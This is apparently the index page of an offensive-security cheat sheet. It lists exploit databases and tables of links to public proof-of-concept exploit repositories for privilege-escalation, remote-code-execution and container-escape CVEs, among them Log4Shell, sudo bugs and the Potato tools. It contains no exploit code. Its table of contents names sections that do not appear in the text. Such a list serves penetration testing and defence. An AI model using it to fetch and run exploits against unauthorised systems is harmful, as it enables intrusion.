# CVE

- [Exploit Databases](#exploit-databases)
- [Resources](#resources)

## Table of Contents

- [CVE-2005-4890: TTY Hijacking / TTY Input Pushback via TIOCSTI](#cve-2005-4890-tty-hijacking--tty-input-pushback-via-tiocsti)
- [CVE-2014-6271: Shellshock RCE PoC](#cve-2014-6271-shellshock-rce-poc)
- [CVE-2016-1531: exim LPE](#cve-2016-1531-exim-lpe)
- [CVE-2019-14287: Sudo Bypass](#cve-2019-14287-sudo-bypass)
- [CVE-2020-1472: ZeroLogon LPE](#cve-2020-1472-zerologon-lpe)
- [CVE-2021–3156: Sudo / sudoedit LPE](#cve-2021-3156-sudo--sudoedit-lpe)
- [CVE-2021-41773, CVE-2021-42013, CVE-2020-17519: Simples Apache Path Traversal (0-day)](#cve-2021-41773-cve-2021-42013-cve-2020-17519-simples-apache-path-traversal-0-day)
- [CVE-2021-42287: NoPac LPE](#cve-2021-42287-nopac-lpe)
- [CVE-2021-43798: Grafana Directory Traversal and Arbitrary File Read (0-day)](#cve-2021-43798-grafana-directory-traversal-and-arbitrary-file-read-0-day)
- [CVE-2021-44228: Log4Shell RCE (0-day)](#cve-2021-44228-log4shell-rce-0-day)
- [CVE-2022-0847: Dirty Pipe LPE](#cve-2022-0847-dirty-pipe-lpe)
- [CVE-2022-1040: Sophos XG Firewall Authentication Bypass RCE](#cve-2022-1040-sophos-xg-authentication-bypass-rce)
- [CVE-2022-21675: Zip Slip](#cve-2022-21675-zip-slip)
- [CVE-2022-22963: Spring4Shell RCE (0-day)](#cve-2022-22963-spring4shell-rce-0-day)
- [CVE-2022-24439: GitPython RCE](#cve-2022-24439-gitpython-rce)
- [CVE-2022-30190: MS-MSDT Follina RCE](#cve-2022-30190-ms-msdt-follina-rce)
- [CVE-2022-31214: Firejail LPE](#cve-2022-31214-firejail-lpe)
- [CVE-2022-44268: ImageMagick Arbitrary File Read PoC](#cve-2022-44268-imagemagick-arbitrary-file-read-poc)
- [CVE-2023-0126: SonicWall SMA1000 Pre-Authentication Path Traversal Vulnerability](#cve-2023-0126-sonicwall-sma1000-pre-authentication-path-traversal-vulnerability)
- [CVE-2023-21716: Microsoft Word RTF Font Table Heap Corruption RCE PoC (Python Implementation)](#cve-2023-21716-microsoft-word-rtf-font-table-heap-corruption-rce-poc-python-implementation)
- [CVE-2023-21746: Windows NTLM EoP LocalPotato LPE](#cve-2023-21746-windows-ntlm-eop-localpotato-lpe)
- [CVE-2023-22515: Confluence Server and Confluence Data Center Broken Access Control (0-day)](#cve-2023-22515-confluence-server-and-confluence-data-center-broken-access-control-0-day)
- [CVE-2023-22809: Sudo Bypass LPE](#cve-2023-22809-sudo-bypass-lpe)
- [CVE-2023-23397: Microsoft Outlook (Click-to-Run) LPE (0-day) (PowerShell Implementation)](#cve-2023-23397-microsoft-outlook-click-to-run-lpe-0-day-powershell-implementation)
- [CVE-2023-32629, CVE-2023-2640: GameOverlay Ubuntu Kernel Exploit LPE (0-day)](#cve-2023-32629-cve-2023-2640-gameoverlay-ubuntu-kernel-exploit-lpe-0-day)
- [CVE-2023-38146: ThemeBleed RCE](#cve-2023-38146-themebleed-rce)
- [CVE-2023-46604: Apache ActiveMQ OpenWire Transport RCE](#cve-2023-46604-apache-activemq-openwire-transport-rce)
- [CVE-2023-4911: Looney Tunables LPE](#cve-2023-4911-looney-tunables-lpe)
- [CVE-2023-7028: GitLab Account Takeover](#cve-2023-7028-gitlab-account-takeover)
- [CVE-2024-4577: PHP-CGI Argument Injection Vulnerability RCE](#cve-2024-4577-php-cgi-argument-injection-vulnerability-rce)
- [CVE-2024-20656: Visual Studio VSStandardCollectorService150 Service LPE](#cve-2024-20656-visual-studio-vsstandardcollectorservice150-service-lpe)
- [CVE-2024-21378: Microsoft Outlook RCE](#cve-2024-21378-microsoft-outlook-rce)
- [CVE-2024-21626: Leaky Vessels Container Escape](#cve-2024-21626-leaky-vessels-container-escape)
- [CVE-2024-23897: Jenkins Arbitrary File Read](#cve-2024-23897-jenkins-arbitrary-file-read)
- [CVE-2024-24919: Check Point Security Gateway Information Disclosure (0-day)](#cve-2024-24919-check-point-security-gateway-information-disclosure-0-day)
- [CVE-2024-32002: Git: git clone RCE](#cve-2024-32002-git-git-clone-rce)
- [CVE-2024-47176: EvilCUPS RCE](#cve-2024-47176-evilcups-rce)
- [CVE-2025-29927: Next.js Authentication Bypass](#cve-2025-29927-nextjs-authentication-bypass)
- [CVE-2025-3155: Yelp File Read](#cve-2025-3155-yelp-file-read)
- [CVE-2025-32463: chwoot sudo LPE](#cve-2025-32463-chwoot-sudo-lpe)
- [CVE-2025-55182: React2Shell RCE](#cve-2025-55182-react2shell-rce)
- [CVE-2025-9074: Docker API Unauthorized Access RCE](#cve-2025-9074-docker-api-unauthorized-access-rce)
- [CVE-2026-24061: GNU Inetutils telnetd RCE](#cve-2026-24061-gnu-inetutils-telnetd-rce)
- [CVE-2026-29000: Authentication Bypass in pac4j-jwt 6.0.3 JwtAuthenticator](#cve-2026-29000-authentication-bypass-in-pac4j-jwt-603-jwtauthenticator)
- [CVE-2026-46300: Fragnesia Universal Linux LPE](#cve-2026-46300-fragnesia-universal-linux-lpe)
- [BadSuccessor Delegated Managed Service Account (dMSA) LPE](#badsuccessor-delegated-managed-service-account-dmsa-lpe)
- [GodPotato LPE](#godpotato-lpe)
- [Juicy Potato LPE](#juicy-potato-lpe)
- [JuicyPotatoNG LPE](#juicypotatong-lpe)
- [MySQL 4.x/5.0 User-Defined Function (UDF) Dynamic Library (2) LPE](#mysql-4x50-user-defined-function-udf-dynamic-library-2-lpe)
- [PrintSpoofer LPE](#printspoofer-lpe)
- [RemotePotato0 LPE](#remotepotato0-lpe)
- [SharpEfsPotato LPE](#sharpefspotato-lpe)
- [Shocker Container Escape](#shocker-container-escape)
- [ThinkPHP < 6.0.14 Remote Code Execution RCE](#thinkphp--6014-remote-code-execution-rce)

## Exploit Databases

| Database | URL |
| --- | --- |
| Exploit Database | https://www.exploit-db.com |
| Sploitus | https://sploitus.com |
| Packet Storm | https://packetstormsecurity.com |
| 0day.today Exploit Database | https://0day.today |

## Resources

| CVE | Descritpion | URL |
| --- | --- | --- |
| CVE-2014-6271 | Shocker RCE | https://github.com/nccgroup/shocker |
| CVE-2014-6271 | Shellshock RCE PoC | https://github.com/zalalov/CVE-2014-6271 |
| CVE-2014-6271 | Shellshocker RCE POCs | https://github.com/mubix/shellshocker-pocs |
| CVE-2016-5195 | Dirty COW LPE | https://github.com/firefart/dirtycow |
| CVE-2016-5195 | Dirty COW '/proc/self/mem' Race Condition (/etc/passwd Method) LPE | https://www.exploit-db.com/exploits/40847 |
| CVE-2016-5195 | Dirty COW 'PTRACE_POKEDATA' Race Condition (/etc/passwd Method) LPE | https://www.exploit-db.com/exploits/40839 |
| CVE-2017-0144 | EternalBlue (MS17-010) RCE | https://github.com/d4t4s3c/Win7Blue |
| CVE-2017-0199 | RTF Dynamite RCE | https://github.com/bhdresh/CVE-2017-0199 |
| CVE-2018-7600 | Drupalgeddon 2 RCE | https://github.com/g0rx/CVE-2018-7600-Drupal-RCE |
| CVE-2018-10933 | libSSH Authentication Bypass | https://github.com/blacknbunny/CVE-2018-10933 |
| CVE-2018-16509 | Ghostscript PIL RCE | https://github.com/farisv/PIL-RCE-Ghostscript-CVE-2018-16509 |
| CVE-2019-14287 | Sudo Bypass LPE | https://github.com/n0w4n/CVE-2019-14287 |
| CVE-2019-18634 | Sudo Buffer Overflow LPE | https://github.com/saleemrashid/sudo-cve-2019-18634 |
| CVE-2019-5736 | RunC Container Escape PoC | https://github.com/Frichetten/CVE-2019-5736-PoC |
| CVE-2019-6447 | ES File Explorer Open Port Arbitrary File Read | https://github.com/fs0c131y/ESFileExplorerOpenPortVuln |
| CVE-2019-7304 | dirty_sock LPE | https://github.com/initstring/dirty_sock |
| CVE-2020-0796 | SMBGhost RCE PoC | https://github.com/chompie1337/SMBGhost_RCE_PoC |
| CVE-2020-1472 | ZeroLogon LPE Checker & Exploitation Code | https://github.com/VoidSec/CVE-2020-1472 |
| CVE-2020-1472 | ZeroLogon LPE Exploitation Script | https://github.com/risksense/zerologon |
| CVE-2020-1472 | ZeroLogon LPE PoC | https://github.com/dirkjanm/CVE-2020-1472 |
| CVE-2020-1472 | ZeroLogon LPE Testing Script | https://github.com/SecuraBV/CVE-2020-1472 |
| CVE-2021-1675,CVE-2021-34527 | PrintNightmare LPE RCE | https://github.com/nemo-wq/PrintNightmare-CVE-2021-34527 |
| CVE-2021-1675 | PrintNightmare LPE RCE (PowerShell Implementation) | https://github.com/calebstewart/CVE-2021-1675 |
| CVE-2021-21972 | vCenter RCE | https://github.com/horizon3ai/CVE-2021-21972 |
| CVE-2021-22204 | ExifTool Command Injection RCE | https://github.com/AssassinUKG/CVE-2021-22204 |
| CVE-2021-22204 | GitLab ExifTool RCE | https://github.com/CsEnox/Gitlab-Exiftool-RCE |
| CVE-2021-22204 | GitLab ExifTool RCE (Python Implementation) | https://github.com/convisolabs/CVE-2021-22204-exiftool |
| CVE-2021-26085 | Confluence Server RCE | https://github.com/Phuong39/CVE-2021-26085 |
| CVE-2021-27928 | MariaDB/MySQL wsrep provider RCE | https://github.com/Al1ex/CVE-2021-27928 |
| CVE-2021-3129 | Laravel Framework RCE | https://github.com/nth347/CVE-2021-3129_exploit |
| CVE-2021-3156 | Sudo / sudoedit LPE  | https://github.com/mohinparamasivam/Sudo-1.8.31-Root-Exploit |
| CVE-2021-3156 | Sudo / sudoedit LPE PoC | https://github.com/blasty/CVE-2021-3156 |
| CVE-2021-3493 | OverlayFS Ubuntu Kernel Exploit LPE | https://github.com/briskets/CVE-2021-3493 |
| CVE-2021-3560 | polkit LPE (C Implementation) | https://github.com/hakivvi/CVE-2021-3560 |
| CVE-2021-3560 | polkit LPE | https://github.com/Almorabea/Polkit-exploit |
| CVE-2021-3560 | polkit LPE PoC | https://github.com/secnigma/CVE-2021-3560-Polkit-Privilege-Esclation |
| CVE-2021-36934 | HiveNightmare LPE | https://github.com/GossiTheDog/HiveNightmare |
| CVE-2021-36942 | PetitPotam | https://github.com/topotam/PetitPotam |
| CVE-2021-36942 | DFSCoerce | https://github.com/Wh04m1001/DFSCoerce |
| CVE-2021-4034 | PwnKit Pkexec Self-contained Exploit LPE | https://github.com/ly4k/PwnKit |
| CVE-2021-4034 | PwnKit Pkexec LPE PoC (1) | https://github.com/dzonerzy/poc-cve-2021-4034 |
| CVE-2021-4034 | PwnKit Pkexec LPE PoC (2) | https://github.com/arthepsy/CVE-2021-4034 |
| CVE-2021-4034 | PwnKit Pkexec LPE PoC (3) | https://github.com/nikaiw/CVE-2021-4034 |
| CVE-2021-40444 | MSHTML builders RCE | https://github.com/aslitsecurity/CVE-2021-40444_builders |
| CVE-2021-40444 | MSHTML Exploit RCE | https://xret2pwn.github.io/CVE-2021-40444-Analysis-and-Exploit/ |
| CVE-2021-40444 | MSHTML RCE PoC | https://github.com/lockedbyte/CVE-2021-40444 |
| CVE-2021-41379 | InstallerFileTakeOver LPE (0-day) (Archive) | https://github.com/klinix5/InstallerFileTakeOver |
| CVE-2021-41379 | InstallerFileTakeOver LPE (0-day) (Fork) | https://github.com/waltlin/CVE-2021-41379-With-Public-Exploit-Lets-You-Become-An-Admin-InstallerFileTakeOver |
| CVE-2021-41773,CVE-2021-42013, CVE-2020-17519 | Simples Apache Path Traversal (0-day) | https://github.com/MrCl0wnLab/SimplesApachePathTraversal |
| CVE-2021-42278,CVE-2021-42287 | sam-the-admin, sAMAccountName Spoofing / Domain Admin Impersonation LPE | https://github.com/WazeHell/sam-the-admin |
| CVE-2021-42278 | sam-the-admin, sAMAccountName Spoofing / Domain Admin Impersonation LPE (Python Implementation) | https://github.com/ly4k/Pachine |
| CVE-2021-42287,CVE-2021-42278 | noPac LPE (1) | https://github.com/cube0x0/noPac |
| CVE-2021-42287,CVE-2021-42278 | noPac LPE (2) | https://github.com/Ridter/noPac |
| CVE-2021-42321 | Microsoft Exchange Server RCE | https://gist.github.com/testanull/0188c1ae847f37a70fe536123d14f398 |
| CVE-2021-44228 | Log4Shell RCE (0-day) | https://github.com/kozmer/log4j-shell-poc |
| CVE-2021-44228 | Log4Shell RCE (0-day) | https://github.com/welk1n/JNDI-Injection-Exploit |
| CVE-2022-0847 | DirtyPipe-Exploit LPE | https://github.com/n3rada/DirtyPipe |
| CVE-2022-0847 | DirtyPipe-Exploits LPE | https://github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits |
| CVE-2022-21999 | SpoolFool, Windows Print Spooler LPE | https://github.com/ly4k/SpoolFool |
| CVE-2022-22963 | Spring4Shell RCE (0-day) | https://github.com/tweedge/springcore-0day-en |
| CVE-2022-23119,CVE-2022-23120 | Trend Micro Deep Security Agent for Linux Arbitrary File Read | https://github.com/modzero/MZ-21-02-Trendmicro |
| CVE-2022-24715 | Icinga Web 2 Authenticated Remote Code Execution RCE | https://github.com/JacobEbben/CVE-2022-24715 |
| CVE-2022-26134 | ConfluentPwn RCE (0-day) | https://github.com/redhuntlabs/ConfluentPwn |
| CVE-2022-30190 | MS-MSDT Follina Attack Vector RCE | https://github.com/JohnHammond/msdt-follina |
| CVE-2022-30190 | MS-MSDT Follina RCE PoC | https://github.com/onecloudemoji/CVE-2022-30190 |
| CVE-2022-30190 | MS-MSDT Follina RCE (Python Implementation) | https://github.com/chvancooten/follina.py |
| CVE-2022-31214 | Firejail / Firejoin LPE | https://seclists.org/oss-sec/2022/q2/188 |
| CVE-2022-31214 | Firejail / Firejoin LPE | https://www.openwall.com/lists/oss-security/2022/06/08/10 |
| CVE-2022-34918 | Netfilter Kernel Exploit LPE | https://github.com/randorisec/CVE-2022-34918-LPE-PoC |
| CVE-2022-46169 | Cacti Authentication Bypass RCE | https://github.com/ariyaadinatha/cacti-cve-2022-46169-exploit |
| CVE-2023-20598 | PDFWKRNL Kernel Driver LPE | https://github.com/H4rk3nz0/CVE-2023-20598-PDFWKRNL |
| CVE-2023-21716 | CVE-2023-21716: Microsoft Word RTF Font Table Heap Corruption RCE PoC (Python Implementation) | https://github.com/Xnuvers007/CVE-2023-21716 |
| CVE-2023-21746 | Windows NTLM EoP LocalPotato LPE | https://github.com/decoder-it/LocalPotato |
| CVE-2023-21768 | Windows Ancillary Function Driver for WinSock LPE POC | https://github.com/chompie1337/Windows_LPE_AFD_CVE-2023-21768 |
| CVE-2023-21817 | Kerberos Unlock LPE PoC | https://gist.github.com/monoxgas/f615514fb51ebb55a7229f3cf79cf95b |
| CVE-2023-22518 | Atlassian Confluence Server Improper Authorization RCE | https://github.com/sanjai-AK47/CVE-2023-22518 |
| CVE-2023-22809 | sudoedit LPE | https://github.com/n3m1dotsys/CVE-2023-22809-sudoedit-privesc |
| CVE-2023-23397 | Microsoft Outlook (Click-to-Run) LPE (0-day) | https://github.com/sqrtZeroKnowledge/CVE-2023-23397_EXPLOIT_0DAY |
| CVE-2023-23397 | Microsoft Outlook (Click-to-Run) LPE (0-day) (PowerShell Implementation) | https://github.com/api0cradle/CVE-2023-23397-POC-Powershell |
| CVE-2023-23397 | Microsoft Outlook (Click-to-Run) LPE (0-day) (Python Implementation) | https://github.com/Trackflaw/CVE-2023-23397 |
| CVE-2023-23752 | Joomla Unauthenticated Information Disclosure | https://github.com/Acceis/exploit-CVE-2023-23752 |
| CVE-2023-25690 | Apache mod_proxy HTTP Request Smuggling PoC | https://github.com/dhmosfunk/CVE-2023-25690-POC |
| CVE-2023-28252 | Windows Common Log File System Driver LPE | https://github.com/fortra/CVE-2023-28252 |
| CVE-2023-28879 | Shell in the Ghost: Ghostscript RCE PoC | https://github.com/AlmondOffSec/PoCs/tree/master/Ghostscript_rce |
| CVE-2023-29357 | Microsoft SharePoint Server LPE | https://github.com/Chocapikk/CVE-2023-29357 |
| CVE-2023-32233 | Use-After-Free in Netfilter nf_tables LPE | https://github.com/Liuk3r/CVE-2023-32233 |
| CVE-2023-32629, CVE-2023-2640 | GameOverlay Ubuntu Kernel Exploit LPE (0-day) | https://twitter.com/liadeliyahu/status/1684841527959273472?s=09 |
| CVE-2023-36874 | Windows Error Reporting Service LPE (0-day) | https://github.com/Wh04m1001/CVE-2023-36874 |
| CVE-2023-38146 | ThemeBleed RCE | https://github.com/gabe-k/themebleed |
| CVE-2023-38831 | WinRAR Exploit (0-day) | https://github.com/b1tg/CVE-2023-38831-winrar-exploit |
| CVE-2023-43641 | GNOME libcue RCE | https://github.com/github/securitylab/tree/0a8ede65e0ac860d195868b093d3ddcbd00e6997/SecurityExploits/libcue/track_set_index_CVE-2023-43641 |
| CVE-2023-46604 | Apache ActiveMQ OpenWire Transport RCE | https://github.com/SaumyajeetDas/CVE-2023-46604-RCE-Reverse-Shell-Apache-ActiveMQ |
| CVE-2023-4911 | Looney Tunables LPE | https://github.com/RickdeJager/CVE-2023-4911 |
| CVE-2023-51467, CVE-2023-49070 | Apache OFBiz Authentication Bypass | https://github.com/jakabakos/Apache-OFBiz-Authentication-Bypass |
| CVE-2023-7028 | GitLab Account Takeover | https://github.com/V1lu0/CVE-2023-7028 |
| CVE-2023-7028 | GitLab Account Takeover | https://github.com/Vozec/CVE-2023-7028 |
| CVE-2024-0582 | Ubuntu Linux Kernel io_uring LPE | https://github.com/ysanatomic/io_uring_LPE-CVE-2024-0582 |
| CVE-2024-1086 | Use-After-Free Linux Kernel Netfilter nf_tables LPE | https://github.com/Notselwyn/CVE-2024-1086 |
| CVE-2024-4577 | PHP-CGI Argument Injection Vulnerability RCE | https://github.com/watchtowrlabs/CVE-2024-4577 |
| CVE-2024-6387 | OpenSSH regreSSHion RCE (1) | https://github.com/zgzhang/cve-2024-6387-poc |
| CVE-2024-6387 | OpenSSH regreSSHion RCE PoC (2) | https://github.com/xonoxitron/regreSSHion |
| CVE-2024-6387 | OpenSSH regreSSHion RCE PoC (3) | https://github.com/l0n3m4n/CVE-2024-6387 |
| CVE-2024-20656 | Visual Studio VSStandardCollectorService150 Service LPE | https://github.com/Wh04m1001/CVE-2024-20656 |
| CVE-2024-21413 | Microsoft Outlook Moniker Link RCE (1) | https://github.com/duy-31/CVE-2024-21413 |
| CVE-2024-21413 | Microsoft Outlook Moniker Link RCE (2) | https://github.com/CMNatic/CVE-2024-21413 |
| CVE-2024-21413 | Microsoft Outlook Moniker Link RCE (3) | https://github.com/xaitax/CVE-2024-21413-Microsoft-Outlook-Remote-Code-Execution-Vulnerability |
| CVE-2024-21626 | Leaky Vessels Container Escape (1) | https://github.com/Wall1e/CVE-2024-21626-POC |
| CVE-2024-21626 | Leaky Vessels Container Escape (2) | https://github.com/NitroCao/CVE-2024-21626 |
| CVE-2024-28897 | Jenkins Arbitrary File Read | https://github.com/CKevens/CVE-2024-23897 |
| CVE-2024-29849 | Veeam Backup Enterprise Manager Authentication Bypass | https://github.com/sinsinology/CVE-2024-29849 |
| CVE-2024-30088 | Microsoft Windows LPE | https://github.com/tykawaii98/CVE-2024-30088 |
| CVE-2024-32002 | Git: git clone RCE | https://github.com/amalmurali47/git_rce |
| CVE-2024-35250 | Untrusted Pointer Dereference in ks.sys Driver LPE | https://github.com/varwara/CVE-2024-35250 |
| CVE-2024-38063 | Windows TCP/IP RCE | https://github.com/ynwarcs/CVE-2024-38063 |
| CVE-2024-38077 | MadLicense Preauth RCE PoC (1) | https://github.com/CloudCrowSec001/CVE-2024-38077-POC |
| CVE-2024-38077 | MadLicense Preauth RCE PoC (2) | https://github.com/qi4L/CVE-2024-38077 |
| CVE-2024-38100 | Leaked Wallpaper LPE | https://github.com/MzHmO/LeakedWallpaper |
| CVE-2024-49138 | Windows Common Log File System Driver LPE | https://github.com/MrAle98/CVE-2024-49138-POC |
| CVE-2025-0282 | Ivanti Connect Secure RCE | https://github.com/absholi7ly/CVE-2025-0282-Ivanti-exploit |
| CVE-2025-1907, CVE-2025-1974 | IngressNightmare RCE | https://github.com/Esonhugh/ingressNightmare-CVE-2025-1974-exps |
| CVE-2025-14847 | MongoBleed MongoDB Unauthenticated Memory Leak Exploit RCE | https://github.com/joe-desimone/mongobleed |
| CVE-2025-24016 | Wazuh Server Unsafe Deserialization (RCE) | https://github.com/MuhammadWaseem29/CVE-2025-24016 |
| CVE-2025-24071 | Windows File Explorer Spoofing Vulnerability (1) | https://github.com/ThemeHackers/CVE-2025-24071 |
| CVE-2025-24071 | Windows File Explorer Spoofing Vulnerability (2) | https://github.com/0x6rss/CVE-2025-24071_PoC |
| CVE-2025-24813 | Apache Tomcat Deserialization RCE (1) | https://github.com/iSee857/CVE-2025-24813-PoC |
| CVE-2025-24813 | Apache Tomcat Deserialization RCE (2) | https://github.com/absholi7ly/POC-CVE-2025-24813 |
| CVE-2025-29927 | Next.js Authentication Bypass | https://zhero-web-sec.github.io/research-and-things/nextjs-and-the-corrupt-middleware |
| CVE-2025-3155 | Yelp File Read | https://gist.github.com/parrot409/e970b155358d45b298d7024edd9b17f2 |
| CVE-2025-30397 | Windows Server 2025 Use-After-Free in JScript.dll (RCE) | https://github.com/mbanyamer/CVE-2025-30397---Windows-Server-2025-JScript-RCE-Use-After-Free- |
| CVE-2025-32463 | chwoot sudo LPE | https://github.com/pr0v3rbs/CVE-2025-32463_chwoot |
| CVE-2025-32756 | Multiple Fortinet Products Vunerability (RCE) | https://github.com/kn0x0x/CVE-2025-32756-POC |
| CVE-2025-33073 | Windows SMB NTLM Reflection | https://github.com/mverschu/CVE-2025-33073 |
| CVE-2025-53770 | ToolShell SharePoint RCE (0-day) (1) | https://github.com/soltanali0/CVE-2025-53770-Exploit |
| CVE-2025-53770 | ToolShell SharePoint RCE (0-day) (2) | https://github.com/MuhammadWaseem29/CVE-2025-53770 |
| CVE-2025-55182 | React2Shell RCE | https://github.com/msanft/CVE-2025-55182 |
| CVE-2025-5777 | Citrix Bleed 2 | https://github.com/bughuntar/CVE-2025-5777 |
| CVE-2025-62215 | Windows Kernel LPE | https://github.com/dexterm300/CVE-2025-62215-exploit-poc |
| CVE-2025-9074 | Docker Desktop (Windows) Container Escape - Host Write via Exposed Engine API | https://github.com/zenzue/CVE-2025-9074 |
| CVE-2026-18204, CVE-2026-144214 | QEMU VM Escape Chain on stock QEMU 10.2.1 via USBDevice.port Forgery aka HostFall | https://github.com/x86byte/HostFall |
| CVE-2026-20817 | Windows Error Reporting ALPC LPE | https://github.com/oxfemale/CVE-2026-20817 |
| CVE-2026-24061 | GNU Inetutils telnetd RCE | https://github.com/SafeBreach-Labs/CVE-2026-24061 |
| CVE-2026-26128 | Windows SMB Server Improper Authentication LPE | https://github.com/jarnovandenbrink/CVE-2026-26128 |
| CVE-2026-27912 | ResetNightmare LPE | https://github.com/Semperis-Community/ResetNightmare |
| CVE-2026-31431 | Copy Fail LPE (1) | https://github.com/theori-io/copy-fail-CVE-2026-31431 |
| CVE-2026-31431 | Copy Fail LPE (2) | https://github.com/painoob/Copy-Fail-Exploit-CVE-2026-31431 |
| CVE-2026-31635 | DirtyDecrypt / DirtyCBC LPE | https://github.com/v12-security/pocs/tree/main/dirtydecrypt |
| CVE-2026-41096 | Windows DNS Client RCE | https://github.com/satchfunky/CVE-2026-41096-POC |
| CVE-2026-41651 | Pack2TheRoot LPE (1) | https://github.com/Vozec/CVE-2026-41651 |
| CVE-2026-41651 | Pack2TheRoot LPE (2) | https://github.com/shibaaa204/Pack2TheRoot |
| CVE-2026-42945 | NGINX Rift RCE | https://github.com/DepthFirstDisclosures/Nginx-Rift |
| CVE-2026-46300 | Fragnesia Universal Linux LPE | https://github.com/v12-security/pocs/blob/main/fragnesia%2FREADME.md |
| CVE-2026-54121 | Certighost | https://github.com/aniqfakhrul/CVE-2026-54121 |
| CVE-2026-63030, CVE-2026-6013 | wp2shell RCE | https://github.com/Icex0/wp2shell-poc |
| CVE-2026-85706 | GitLab Unauthenticated Arbitrary File Read | https://github.com/guneykabel/cve-2026-85706 |
| CVE-2026-109618, CVE-2026-109619 |  php2shell RCE (1) | https://github.com/ikow/php2shell-poc |
| CVE-2026-109618, CVE-2026-109619 |  php2shell RCE (2) | https://github.com/JoasASantos/php2shell-exploit |
| CVE-2026-123007 | NGINX HTTP/2 Integer Underflow RCE | https://github.com/sfewer-r7/CVE-2026-123007 |
| CVE-2026-123158 | *sshole OpenSSH Password Authentication Bypass RCE | https://github.com/0xsyr0/CVE-2026-123158-POC |
| CVE-2026-142748 | NemesIIS RCE PoC (1) | https://github.com/dinosn/CVE-2026-142748 |
| CVE-2026-142748 | NemesIIS RCE PoC (2) | https://github.com/AabyssZG/NemesIIS-CVE-2026-142748 |
| CVE-2026-142748 | NemesIIS RCE PoC (3) | https://github.com/dinosn/CVE-2026-142748-htb-lab |
| CVE-2026-142748 | NemesIIS RCE PoC (4) | https://github.com/stevenyu113228/nemesiis-cve-2026-142748 |
| CVE-2026-145705 | IIS2Bleed RCE PoC | https://github.com/thecybergeek/iis2bleed-research |
| CVE-2026-145930 | DirtyWrap LPE | https://github.com/AgusNicco/DirtyWrap |

### Miscellaneous Exploits

| CVE | Descritpion | URL |
| --- | --- | --- |
| n/a | BadSuccessor LPE | https://github.com/ibaiC/BadSuccessor |
| n/a | BlueHammer LPE (1) | https://git.projectnightcrawler.dev/NightmareEclipse/BlueHammer |
| n/a | BlueHammer LPE (2) | https://github.com/0xjustBen/BlueHammer |
| n/a | Dirty Frag Universal Linux LPE | https://github.com/V4bel/dirtyfrag |
| n/a | dompdf RCE (0-day) | https://github.com/positive-security/dompdf-rce |
| n/a | dompdf XSS to RCE (0-day) | https://positive.security/blog/dompdf-rce |
| n/a | GSM Linux Kernel LPE (1) | https://github.com/jmpe4x/GSM_Linux_Kernel_LPE_Nday_Exploit |
| n/a | GSM Linux Kernel LPE (2) | https://github.com/YuriiCrimson/ExploitGSM |
| n/a | GreatXML Bitlocker Bypass | https://git.projectnightcrawler.dev/NightmareEclipse/GreatXML |
| n/a | GreenPlasma Windows CTFMON Arbitrary Section Creation LPE | https://git.projectnightcrawler.dev/NightmareEclipse/GreenPlasma |
| n/a | Microsoft ms-photos URI NTLM Leak (0-day) | https://github.com/rubenformation/ms-photos_NTLM_Leak |
| n/a | MiniPlasma CVE-2020-17103 partially patched cldflt.sys LPE | https://git.projectnightcrawler.dev/NightmareEclipse/MiniPlasma |
| n/a | NoFilter LPE | https://github.com/deepinstinct/NoFilter |
| n/a | OfflineSAM LPE | https://github.com/gtworek/PSBits/tree/master/OfflineSAM |
| n/a | OfflineAddAdmin2 LPE | https://github.com/gtworek/PSBits/tree/master/OfflineSAM/OfflineAddAdmin2 |
| n/a | PrintSpoofer LPE (1) | https://github.com/dievus/printspoofer |
| n/a | PrintSpoofer LPE (2) | https://github.com/itm4n/PrintSpoofer |
| n/a | RedSun LPE | https://git.projectnightcrawler.dev/NightmareEclipse/RedSun |
| n/a | RoquePlanet LPE | https://git.projectnightcrawler.dev/NightmareEclipse/RoguePlanet |
| n/a | SharpSuccessor LPE | https://github.com/logangoins/SharpSuccessor |
| n/a | SignDrop LPE (0-day) | https://git.projectnightcrawler.dev/NightmareEclipse/SignDrop |
| n/a | ShieldBreak LPE (0-day) | https://git.projectnightcrawler.dev/NightmareEclipse/ShieldBreak |
| n/a | ShieldCrash LPE | https://git.projectnightcrawler.dev/NightmareEclipse/ShieldCrash |
| n/a | Shocker Container Escape | https://github.com/gabrtv/shocker |
| n/a | ssh-keysign-pwn | https://github.com/0xdeadbeefnetwork/ssh-keysign-pwn |
| n/a | StorSvc LPE | https://github.com/blackarrowsec/redteam-research/tree/master/LPE%20via%20StorSvc |
| n/a | SystemNightmare LPE | https://github.com/GossiTheDog/SystemNightmare |
| n/a | UnDefend LPE | https://git.projectnightcrawler.dev/NightmareEclipse/UnDefend |
| n/a | YellowKey Bitlocker Bypass | https://git.projectnightcrawler.dev/NightmareEclipse/YellowKey |

### Vegetable Exploits

| CVE | Descritpion | URL |
| --- | --- | --- |
| n/a | ADCSCoercePotato LPE | https://github.com/decoder-it/ADCSCoercePotato |
| n/a | CoercedPotato LPE | https://github.com/Prepouce/CoercedPotato |
| n/a | CouchPotato LPE | https://github.com/aaron-kidwell/CouchPotato |
| n/a | DCOMPotato LPE | https://github.com/zcgonvh/DCOMPotato |
| n/a | DeadPotato LPE | https://github.com/lypd0/DeadPotato |
| n/a | GenericPotato LPE | https://github.com/micahvandeusen/GenericPotato |
| n/a | GodPotato LPE | https://github.com/BeichenDream/GodPotato |
| n/a | JuicyPotato LPE | https://github.com/ohpe/juicy-potato |
| n/a | Juice-PotatoNG LPE | https://github.com/antonioCoco/JuicyPotatoNG |
| n/a | MultiPotato LPE | https://github.com/S3cur3Th1sSh1t/MultiPotato |
| n/a | RemotePotato0 LPE | https://github.com/antonioCoco/RemotePotato0 |
| n/a | RoguePotato LPE | https://github.com/antonioCoco/RoguePotato |
| n/a | RottenPotatoNG LPE | https://github.com/breenmachine/RottenPotatoNG |
| n/a | RustPotato LPE | https://github.com/safedv/RustPotato |
| n/a | S4UTomato LPE | https://github.com/wh0amitz/S4UTomato |
| n/a | SharpEfsPotato LPE | https://github.com/bugch3ck/SharpEfsPotato |
| n/a | SigmaPotato LPE | https://github.com/tylerdotrar/SigmaPotato |
| n/a | SweetPotato LPE | https://github.com/CCob/SweetPotato |
| n/a | SweetPotato LPE | https://github.com/uknowsec/SweetPotato |

### Exploit Collections

| CVE | Descritpion | URL |
| --- | --- | --- |
| n/a | bin-sploits | https://gitlab.com/exploit-database/exploitdb-bin-sploits |
| n/a | Kernelhub | https://github.com/Ascotbe/Kernelhub |
| n/a | Next.js v16.2.4 Exploit Collection | https://github.com/dwisiswant0/next-16.2.4-pocs |
| n/a | Pre-compiled Windows Exploits | https://github.com/abatchy17/WindowsExploits |
